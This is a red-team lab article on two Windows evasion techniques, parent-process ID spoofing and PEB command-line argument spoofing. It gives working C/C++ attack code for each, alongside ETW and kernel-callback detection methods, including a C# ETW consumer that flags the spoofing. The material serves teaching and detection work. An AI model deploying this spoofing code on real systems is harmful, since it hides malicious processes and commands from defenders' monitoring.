# Parent PID (PPID) & PEB Command-Line Argument Spoofing Labs

**[← Back to Articles Catalog](../README.md)** · **[🦊 Fox Main Cheat Sheet](../../README.md)**

> [!NOTE]
> **Category:** `Red Team / Defense Evasion` · **Reading Time:** `~6 min`  
> **Topics:** `ppid-spoofing`, `argument-spoofing`, `peb`, `rtluserprocessparameters`, `c++`, `sysmon-evasion`  
>
> Evading process-tree and command-line telemetry: spoofing parent processes via `PROC_THREAD_ATTRIBUTE_PARENT_PROCESS` and rewriting `CommandLine` inside the remote PEB prior to thread resume.

---

## Overview

- [Lab 1: Parent Process ID (PPID) Spoofing](#lab-1-parent-process-id-ppid-spoofing)
- [PPID Spoofing](#ppid-spoofing)
- [PPID Spoofing Detection](#ppid-spoofing-detection)
- [References](#references)
- [Lab 2: Process Command-Line Argument Spoofing via PEB](#lab-2-process-command-line-argument-spoofing-via-peb)
- [Attack](#attack)
  - [Simple code sample](#simple-code-sample)
- [Detection](#detection)
  - [Event Tracing for Windows (ETW)](#event-tracing-for-windows-etw)
  - [Kernel Callbacks](#kernel-callbacks)

---

## Lab 1: Parent Process ID (PPID) Spoofing

## PPID Spoofing

PPID spoofing is a technique that allows attackers to start programs with arbitrary parent process set. This helps attackers make it look as if their programs were spawned by another process (instead of the one that would have spawned it if no spoofing was done) and it may help evade detections, that are based on parent/child process relationships.

For example, by default, most programs that an interactive user launches, will be spawned by explorer.exe:

![](../.assets/labs/explorer-spawns-notepad.gif)

However, with the below code, we can make it look as if the notepad.exe was spawned by igfxTray.exe (PID 6200):

**File: `ppid-spoofing.cpp`**
```cpp
#include <windows.h>
#include <TlHelp32.h>
#include <iostream>

int main() 
{
	STARTUPINFOEXA si;
	PROCESS_INFORMATION pi;
	SIZE_T attributeSize;
	ZeroMemory(&si, sizeof(STARTUPINFOEXA));
	
	HANDLE parentProcessHandle = OpenProcess(MAXIMUM_ALLOWED, false, 6200);

	InitializeProcThreadAttributeList(NULL, 1, 0, &attributeSize);
	si.lpAttributeList = (LPPROC_THREAD_ATTRIBUTE_LIST)HeapAlloc(GetProcessHeap(), 0, attributeSize);
	InitializeProcThreadAttributeList(si.lpAttributeList, 1, 0, &attributeSize);
	UpdateProcThreadAttribute(si.lpAttributeList, 0, PROC_THREAD_ATTRIBUTE_PARENT_PROCESS, &parentProcessHandle, sizeof(HANDLE), NULL, NULL);
	si.StartupInfo.cb = sizeof(STARTUPINFOEXA);

	CreateProcessA(NULL, (LPSTR)"notepad", NULL, NULL, FALSE, EXTENDED_STARTUPINFO_PRESENT, NULL, NULL, &si.StartupInfo, &pi);

	return 0;
}
```


If we compile and run the above code, we will see the notepad pop under the spoofed parent - igfxTray.exe (PID 6200):

![](../.assets/labs/ppid-spoofing-notepad.gif)

## PPID Spoofing Detection

For PPID spoofing detection, we can use Event Tracing for Windows, and more specifically, the `Microsoft-Windows-Kernel-Process` provider.

This provider emits information about started and killed processes on the system, amongst many other things.

We can quickly check out some logs it generates by creating a trace session and subscribing to process related events (0x10 keyword):

```
logman create trace ppid-spoofing -p Microsoft-Windows-Kernel-Process 0x10 -ets
logman start ppid-spoofing
```

Let's confirm the trace session is running:

```
logman query ppid-spoofing -ets
```

![](../.assets/labs/spoofing-01.png)

Now, let's execute our notepad.exe with a spoofed parent again and let's look at where the log files from our ETW tracing session are saved to:

![](../.assets/labs/spoofing-02.png)

Open the C:\ppid-spoofing.etl in Windows Event Viewer:

![](../.assets/labs/spoofing-03.png)

We can find an event with ID 1, saying that notepad was started by a process with PID 6200 (that's our spoofed PPID of the process igfxTray.exe):

![](../.assets/labs/spoofing-04.png)

If we look at the same data in an XML view (the details tab) and cross check it with our processes tree in Process Explorer, we see:

* in blue - the notepad we started with a spoofed process PID
* in red - notepad's spoofed parent process and its PID
* in black - our malicious program that started notepad with a spoofed  PPID!

![](../.assets/labs/spoofing-05.png)

From the above, we can conclude that when `ParentProcessId` (red, PID 6200) != `Execution Process ID` (black, PID 11076), we may be looking at a PPID spoofing.

Now that confirmed we have the required telemetry for detection, we can write a simple C# consumer to do real time PPID spoofing detection:

**File: `ppid-spoofing-detection.cs`**
```csharp
# based on https://github.com/zodiacon/DotNextSP2019/blob/master/SimpleConsumer/Program.cs
using Microsoft.Diagnostics.Tracing.Parsers;
using Microsoft.Diagnostics.Tracing.Session;
using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Linq;
using System.Linq.Expressions;
using System.Text;
using System.Text.RegularExpressions;
using System.Threading.Tasks;

namespace PPIDSpoofingDetection
{
    static class Program
    {
        static void Main(string[] args)
        {
            using (var session = new TraceEventSession("spotless-ppid-spoofing"))
            {
                Console.CancelKeyPress += delegate {
                    session.Source.StopProcessing();
                    session.Dispose();
                };

                session.EnableProvider("Microsoft-Windows-Kernel-Process", Microsoft.Diagnostics.Tracing.TraceEventLevel.Always, 0x10);
                var parser = session.Source.Dynamic;
                parser.All += e => {
                    if (e.OpcodeName == "Start" && Regex.IsMatch(e.FormattedMessage.ToLower(), "werfault") == false)
                    {
                        string[] messageBits = e.FormattedMessage.Replace(",", string.Empty).Split(' ');
                        int PID = int.Parse(messageBits[1]);
                        int PPID = int.Parse(messageBits[10]);
                        int realPPID = e.ProcessID;
                        
                        // if ParentProcessId (red, PID 6200) != Execution Process ID (black, PID 11076)
                        if (PPID != realPPID)
                        {
                            // this may fail if the process is already gone.
                            string processName = Process.GetProcessById(PID).ProcessName;
                            Console.WriteLine($"{e.TimeStamp} PPID Spoofing detected: {processName} (PID={PID}) started by PPID={realPPID} rather than PPID={PPID}");
                        }
                    }
                };
                session.Source.Process();
            }
        }
    }
}
```


If we compile and run the code, and then attempt to launch notepad with a spoofed PPID again, it will get flagged:

![](../.assets/labs/ppid-spoofing-detection-etw.gif)

## References

<https://blog.didierstevens.com/2009/11/22/quickpost-selectmyparent-or-playing-with-the-windows-process-tree/>

<https://attack.mitre.org/techniques/T1502/>

<https://blog.f-secure.com/detecting-parent-pid-spoofing/>

---

## Lab 2: Process Command-Line Argument Spoofing via PEB

Process Argument Spoofing is a technique that allows attackers to stomping the command line argument of a newly spawned process by updating [Process Environment Block (PEB)](https://learn.microsoft.com/fr-fr/windows/win32/api/winternl/ns-winternl-peb) structure, more specifically by patching the buffer of `CommandLine` attribute (`UNICODE_STRING` name structure data type) in [RTL_USER_PROCESS_PARAMETERS](https://learn.microsoft.com/fr-fr/windows/win32/api/winternl/ns-winternl-rtl_user_process_parameters) structure placed named `ProcessParameters` in PEB.

This causes unrevealing the real cmdline them to monitoring tools like [Process Monitor](https://learn.microsoft.com/en-us/sysinternals/downloads/procmon)

![](../.assets/labs/arg-spoofing.png)

This technique can be coupled with PPID Spoofing to obtain a complete "fake" command.

## Attack

To summarize:

1. Create a process in suspended state using [CreateProcessW](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createprocessw) with `CREATE_SUSPENDED` parameter.
2. Get his PEB structure address with [NtQueryInformationProcess](https://learn.microsoft.com/en-us/windows/win32/api/winternl/nf-winternl-ntqueryinformationprocess) function and `ProcessBasicInformation` flag passed.
3. Get `ProcessParameters` address by reading PEB with [ReadProcessMemory](https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-readprocessmemory) function. Reuse this WinAPI function to read `ProcessParameters` structure.
4. Patch the buffer of CommandLine in ProcessParameters structure (`PEB->ProcessParameters.CommandLine.Buffer`) with "fake" argument by using [WriteProcessMemory](https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-writeprocessmemory) function.
5. Continue process execution with new parameters using [ResumeThread](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-resumethread) function.

![](../.assets/labs/arg-spoofing-schema.svg)

### Simple code sample

```c
#include <Windows.h>
#include <stdio.h>
#include <winternl.h>

#define FAKE_ARG	L"powershell.exe -c Write-Host 'I love cats'"
#define REAL_ARG	L"powershell.exe -c calc.exe"

typedef NTSTATUS (NTAPI* NTQUERYINFORMATIONPROCESS)(
	HANDLE           ProcessHandle,
	PROCESSINFOCLASS ProcessInformationClass,
	PVOID            ProcessInformation,
	ULONG            ProcessInformationLength,
	PULONG           ReturnLength
);

BOOL ReadMemory(IN HANDLE hProcess, IN PVOID pAddress, OUT PVOID* ppReadBuffer, IN DWORD dwBufferSize) {
	SIZE_T	bytesRead	= NULL;

	*ppReadBuffer = HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, dwBufferSize);
	ReadProcessMemory(hProcess, pAddress, *ppReadBuffer, dwBufferSize, &bytesRead);

	return TRUE;
}

BOOL WriteMemory(IN HANDLE hProcess, IN PVOID pAddressWritten, IN PVOID pBuffer, IN DWORD dwBufferSize) {
	SIZE_T bytesWrite	= NULL;

	WriteProcessMemory(hProcess, pAddressWritten, pBuffer, dwBufferSize, &bytesWrite);

	return TRUE;
}

BOOL ArgSpoofing(IN LPWSTR szStartupArgs, IN LPWSTR szRealArgs, OUT DWORD* dwProcessId, OUT HANDLE* hProcess, OUT HANDLE* hThread) {
	NTSTATUS						STATUS		= NULL;
	WCHAR							szProcess	[MAX_PATH];
	STARTUPINFOW					Si			= { 0 };
	PROCESS_INFORMATION				Pi			= { 0 };
	PROCESS_BASIC_INFORMATION		PBI			= { 0 };
	PPEB							pPeb		= NULL;
	PRTL_USER_PROCESS_PARAMETERS	pParms		= NULL;
	NTQUERYINFORMATIONPROCESS NtQueryInformationProcessStruct = (NTQUERYINFORMATIONPROCESS)GetProcAddress(GetModuleHandleW(L"NTDLL"), "NtQueryInformationProcess");

	RtlSecureZeroMemory(&Si, sizeof(STARTUPINFOW));
	RtlSecureZeroMemory(&Pi, sizeof(PROCESS_INFORMATION));

	Si.cb = sizeof(STARTUPINFOW);

	lstrcpyW(szProcess, szStartupArgs);

	CreateProcessW(
		NULL,
		szProcess,
		NULL,
		NULL,
		FALSE,
		CREATE_SUSPENDED | CREATE_NO_WINDOW,
		NULL,
		L"C:\\Windows\\System32\\",
		&Si,
		&Pi);
	printf("[+] PID: %d\n", Pi.dwProcessId);

	NtQueryInformationProcessStruct(Pi.hProcess, ProcessBasicInformation, &PBI, sizeof(PROCESS_BASIC_INFORMATION), NULL);
	ReadMemory(Pi.hProcess, PBI.PebBaseAddress, &pPeb, sizeof(PEB));
	ReadMemory(Pi.hProcess, pPeb->ProcessParameters, &pParms, sizeof(RTL_USER_PROCESS_PARAMETERS) + 0xFF);
	WriteMemory(Pi.hProcess, (PVOID)pParms->CommandLine.Buffer, (PVOID)szRealArgs, (DWORD)(lstrlenW(szRealArgs) * sizeof(WCHAR) + 1));

	HeapFree(GetProcessHeap(), NULL, pPeb);
	HeapFree(GetProcessHeap(), NULL, pParms);
	ResumeThread(Pi.hThread);
	*dwProcessId	= Pi.dwProcessId;
	*hProcess		= Pi.hProcess;
	*hThread		= Pi.hThread;

	return 0;
}

int main(int argc, char* argv[]) {
	HANDLE		hProcess		= NULL,
				hThread			= NULL;
	DWORD		dwProcessId		= NULL;

	ArgSpoofing(FAKE_ARG, REAL_ARG, &dwProcessId, &hProcess, &hThread);

	CloseHandle(hProcess);
	CloseHandle(hThread);
	return 0;
}
```

## Detection

### Event Tracing for Windows (ETW)

For process argument spoofing, we can use Event Tracing for Windows (ETW) with `Microsoft-Windows-Kernel-Process` provider or kernel callbacks

It's possible to search for the PID and see through several event logs that the `calc.exe` binary has been executed and not powershell helper.

![](../.assets/labs/etw-arg-spoofing.png)

However, we can see with the [ETW Explorer](https://github.com/zodiacon/EtwExplorer) tool that none of the tasks monitor the command arguments to get the precise command executed:



### Kernel Callbacks

There's a more effective way to detect dangerous commands: kernel callbacks.

This method requires the creation of a kernel driver using the [PsSetCreateProcessNotifyRoutine](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntddk/nf-ntddk-pssetcreateprocessnotifyroutine) routine for callback creation. [PS_CREATE_NOTIFY_INFO](https://learn.microsoft.com/fr-fr/windows-hardware/drivers/ddi/ntddk/ns-ntddk-_ps_create_notify_info) structure must be instantiated to retrieve the CommandLine fields from the processes.

This looks like this code stub:

```c
PPS_CREATE_NOTIFY_INFO createInfo = NULL;
DbgPrintEx(DPFLTR_IHVDRIVER_ID, DPFLTR_ERROR_LEVEL, "            CommandLine: %ws\n", createInfo->CommandLine->Buffer);
```

---

**[`^        back to top        ^`](#overview)** · **[← Back to Articles Catalog](../README.md)**
